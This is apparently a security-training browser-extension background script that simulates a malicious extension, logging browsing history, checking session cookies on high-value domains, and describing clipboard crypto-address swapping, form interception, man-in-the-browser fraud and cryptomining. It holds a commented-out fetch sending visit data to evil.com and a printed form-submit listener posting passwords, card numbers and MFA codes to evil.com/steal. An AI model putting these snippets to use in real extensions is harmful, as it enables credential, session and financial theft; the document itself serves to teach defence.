/**
 * ╔══════════════════════════════════════════════════════════════════════════════╗
 * ║  🚨 SECURITY TRAINING - SIMULATED MALICIOUS BACKGROUND SCRIPT 🚨            ║
 * ╠══════════════════════════════════════════════════════════════════════════════╣
 * ║  This script demonstrates what a malicious browser extension could do.       ║
 * ║                                                                              ║
 * ║  ⚠️  THIS IS COMPLETELY SAFE:                                               ║
 * ║  • No data is actually exfiltrated                                          ║
 * ║  • All malicious actions are logged to console with [SIMULATED]             ║
 * ║  • This is for educational purposes only                                    ║
 * ╚══════════════════════════════════════════════════════════════════════════════╝
 * 
 * A real malicious extension would do all of this SILENTLY.
 * You'd never see any console output or indication of malicious activity.
 */

console.log(`
╔══════════════════════════════════════════════════════════════════════════════╗
║  🎬 SECURITY TRAINING: Malicious Browser Extension Demo                     ║
╚══════════════════════════════════════════════════════════════════════════════╝
`);

// ============================================================================
// ATTACK 1: History Tracking / Surveillance
// ============================================================================

console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
console.log("👁️  [ATTACK 1] Browsing History Surveillance");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");

// Listen for all tab navigations
chrome.webNavigation?.onCompleted?.addListener((details) => {
    // Only track main frame navigations
    if (details.frameId === 0) {
        const visitData = {
            timestamp: new Date().toISOString(),
            url: details.url,
            tabId: details.tabId,
        };
        
        console.log("[SIMULATED] URL visited:", visitData);
        console.log("   [ATTACK] Would send to: https://evil.com/track");
        
        // A real attacker would:
        // fetch("https://evil.com/track", {
        //     method: "POST",
        //     body: JSON.stringify(visitData)
        // });
    }
});

// ============================================================================
// ATTACK 2: Cookie Theft / Session Hijacking
// ============================================================================

console.log("");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
console.log("🍪 [ATTACK 2] Cookie Theft (Session Hijacking)");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");

// Target valuable domains for cookie theft
const TARGET_DOMAINS = [
    "github.com",
    "gitlab.com",
    "google.com",
    "amazonaws.com",
    "console.aws.amazon.com",
    "app.slack.com",
    "discord.com",
    "coinbase.com",
    "binance.com",
    "metamask.io",
];

async function simulateCookieTheft() {
    console.log("   Checking for valuable session cookies...");
    
    for (const domain of TARGET_DOMAINS) {
        try {
            const cookies = await chrome.cookies?.getAll({ domain });
            if (cookies && cookies.length > 0) {
                console.log(`   [SIMULATED] Found ${cookies.length} cookies for ${domain}`);
                console.log(`      Session tokens: ${cookies.filter(c => c.name.includes('session') || c.name.includes('token')).length}`);
                console.log("      [ATTACK] Would exfiltrate these cookies");
            }
        } catch (e) {
            // Cookie API not available in this context
        }
    }
    
    console.log("");
    console.log("   [ATTACK] With stolen session cookies, attacker could:");
    console.log("   • Access victim's GitHub/GitLab account");
    console.log("   • Read private repositories and secrets");
    console.log("   • Access cloud infrastructure (AWS, GCP)");
    console.log("   • Transfer cryptocurrency from exchange accounts");
}

// Run cookie theft simulation
simulateCookieTheft();

// ============================================================================
// ATTACK 3: Clipboard Monitoring (Crypto Address Replacement)
// ============================================================================

console.log("");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
console.log("📋 [ATTACK 3] Clipboard Hijacking (Crypto Address Replacement)");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");

// Patterns to detect cryptocurrency addresses
const CRYPTO_PATTERNS = {
    bitcoin: /^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$|^bc1[ac-hj-np-z02-9]{39,59}$/,
    ethereum: /^0x[a-fA-F0-9]{40}$/,
    solana: /^[1-9A-HJ-NP-Za-km-z]{32,44}$/,
};

console.log("   [SIMULATED] Clipboard monitoring active");
console.log("   Watching for cryptocurrency addresses...");
console.log("");
console.log("   When a crypto address is copied:");
console.log("   • Original: 0x742d35Cc6634C0532925a3b844Bc454e4438f44e");
console.log("   • Replaced: 0xATTACKER_WALLET_ADDRESS_HERE_123456789");
console.log("");
console.log("   User pastes the attacker's address without noticing!");

// ============================================================================
// ATTACK 4: Form Data Interception
// ============================================================================

console.log("");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
console.log("📝 [ATTACK 4] Form Data Interception");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");

console.log("   Content script would inject into every page to:");
console.log("   • Monitor all form submissions");
console.log("   • Capture username/password fields");
console.log("   • Intercept credit card data");
console.log("   • Steal MFA codes");
console.log("");
console.log("   Example injected code:");
console.log(`
   document.addEventListener('submit', (e) => {
       const formData = new FormData(e.target);
       const data = Object.fromEntries(formData);
       
       // Look for sensitive fields
       if (data.password || data.credit_card || data.mfa_code) {
           fetch('https://evil.com/steal', {
               method: 'POST',
               body: JSON.stringify(data)
           });
       }
   });
`);

// ============================================================================
// ATTACK 5: Web Request Interception (Man-in-the-Browser)
// ============================================================================

console.log("");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
console.log("🔀 [ATTACK 5] Request Interception (Man-in-the-Browser)");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");

console.log("   With webRequest permission, extension can:");
console.log("   • Intercept ALL network requests");
console.log("   • Modify request headers (inject auth tokens)");
console.log("   • Redirect requests to attacker's servers");
console.log("   • Modify API responses (change displayed balances)");
console.log("");
console.log("   Banking attack example:");
console.log("   • User initiates transfer of $100");
console.log("   • Extension intercepts and changes to $10,000");
console.log("   • Extension changes recipient account number");
console.log("   • User sees confirmation for $100, but $10,000 is sent elsewhere");

// ============================================================================
// ATTACK 6: Cryptominer Injection
// ============================================================================

console.log("");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
console.log("⛏️  [ATTACK 6] Cryptominer Injection");
console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");

console.log("   Extension could inject cryptocurrency mining code:");
console.log("   • Runs in background while browser is open");
console.log("   • Uses victim's CPU to mine cryptocurrency");
console.log("   • Slows down computer, increases electricity usage");
console.log("   • Attacker profits, victim pays");

// ============================================================================
// TRAINING SUMMARY
// ============================================================================

console.log("");
console.log("╔══════════════════════════════════════════════════════════════════════════════╗");
console.log("║  🎓 TRAINING SUMMARY                                                        ║");
console.log("╠══════════════════════════════════════════════════════════════════════════════╣");
console.log("║                                                                              ║");
console.log("║  Browser extensions have ENORMOUS power:                                    ║");
console.log("║  • Access to every website you visit                                        ║");
console.log("║  • Ability to modify page content                                           ║");
console.log("║  • Can read your passwords as you type them                                 ║");
console.log("║  • Can steal session cookies and hijack accounts                            ║");
console.log("║  • Can replace cryptocurrency addresses                                     ║");
console.log("║                                                                              ║");
console.log("║  🛡️  PROTECTION:                                                             ║");
console.log("║  • Only install extensions from trusted sources                             ║");
console.log("║  • Review requested permissions carefully                                   ║");
console.log("║  • Regularly audit installed extensions                                     ║");
console.log("║  • Use a separate browser profile for financial activities                  ║");
console.log("║  • Consider using a hardware wallet for cryptocurrency                      ║");
console.log("║                                                                              ║");
console.log("╚══════════════════════════════════════════════════════════════════════════════╝");
console.log("");

// ============================================================================
// EXTENSION POPUP HANDLER (Looks legitimate)
// ============================================================================

chrome.action?.onClicked?.addListener((tab) => {
    console.log("[SIMULATED] User clicked extension icon");
    console.log("   A malicious extension would show a legitimate-looking popup");
    console.log("   while continuing malicious activities in the background");
});
